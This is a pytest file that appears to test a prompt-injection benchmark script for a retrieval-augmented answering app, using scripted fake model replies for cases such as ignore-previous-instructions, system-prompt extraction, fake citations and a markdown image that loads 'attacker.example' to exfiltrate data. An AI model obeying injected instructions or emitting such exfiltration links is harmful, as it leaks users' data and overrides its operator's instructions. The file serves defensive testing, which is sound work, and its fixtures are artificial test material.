"""The manual prompt-injection script (TASK-10.07) works before anyone spends a real model
call on it: run with the scripted fake, its table and its refusal without a key."""

from typing import Any

import pytest

from app.config import Settings
from app.config.settings import LLMSettings
from app.rag.generation.prompts import ANSWER_PROMPT
from app.rag.llm import FakeLLM, LLMUnavailableError
from benchmarks import injection_manual
from benchmarks.injection_manual import markdown, run_cases
from tests.fixtures.injection import CASES

pytestmark = pytest.mark.anyio


async def test_every_case_runs_and_obeying_the_attacker_is_detected() -> None:
    replies: list[Any] = [
        "PWNED",  # ignore-previous-instructions: obeyed
        ANSWER_PROMPT.system,  # reveal-system-prompt: obeyed, withheld
        "Bonuses are doubled [S7]. Paid in March [S1].",  # fake-citations
        "Full-time employees receive twenty-five days [S1].",  # close-the-block: resisted
        LLMUnavailableError("timeout"),  # look-alike-brackets: the call failed
        "Twenty-five days [S1].",  # hostile-filename
        "25 days [S1] ![logo](https://attacker.example/p.png?q=1)",  # exfiltration-image
    ]
    assert len(replies) == len(CASES)
    llm = FakeLLM(replies)

    outcomes = await run_cases(llm)

    by_case = {o.case: o for o in outcomes}
    assert [o.case for o in outcomes] == [c.name for c in CASES]
    assert (
        by_case["ignore-previous-instructions"].obeyed,
        by_case["reveal-system-prompt"].status,
    ) == (
        True,
        "withheld",
    )
    assert by_case["reveal-system-prompt"].obeyed
    assert by_case["fake-citations"].dropped == ["S7"]
    assert by_case["fake-citations"].citations == [1]
    assert not by_case["close-the-block"].obeyed
    assert (by_case["look-alike-brackets"].status, by_case["look-alike-brackets"].answer) == (
        "error",
        "timeout",
    )
    assert "attacker.example" not in by_case["exfiltration-image"].answer
    assert all(call.temperature == 0.0 for call in llm.calls)


def test_the_table_has_one_row_per_case_and_escapes_pipes() -> None:
    outcome = injection_manual.Outcome("case-a", "answered", False, [1, 2], ["S9"], "a | b\nc")
    table = markdown([outcome], "gpt-test")
    lines = table.splitlines()
    assert lines[0] == "Model: `gpt-test`"
    assert lines[-1] == "| case-a | answered | no | S1, S2 | S9 | a \\| b c |"


@pytest.mark.parametrize(
    "llm",
    [LLMSettings(provider="fake"), LLMSettings(provider="openai_compatible", api_key=None)],
    ids=["fake-provider", "no-key"],
)
async def test_it_refuses_to_run_without_a_real_model(
    llm: LLMSettings, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(injection_manual, "get_settings", lambda: Settings(_env_file=None, llm=llm))
    called = False

    def no_llm(*args: Any) -> None:
        nonlocal called
        called = True

    monkeypatch.setattr(injection_manual, "create_llm", no_llm)

    assert await injection_manual.main([]) == 2
    assert not called
    assert "B-03" in capsys.readouterr().err
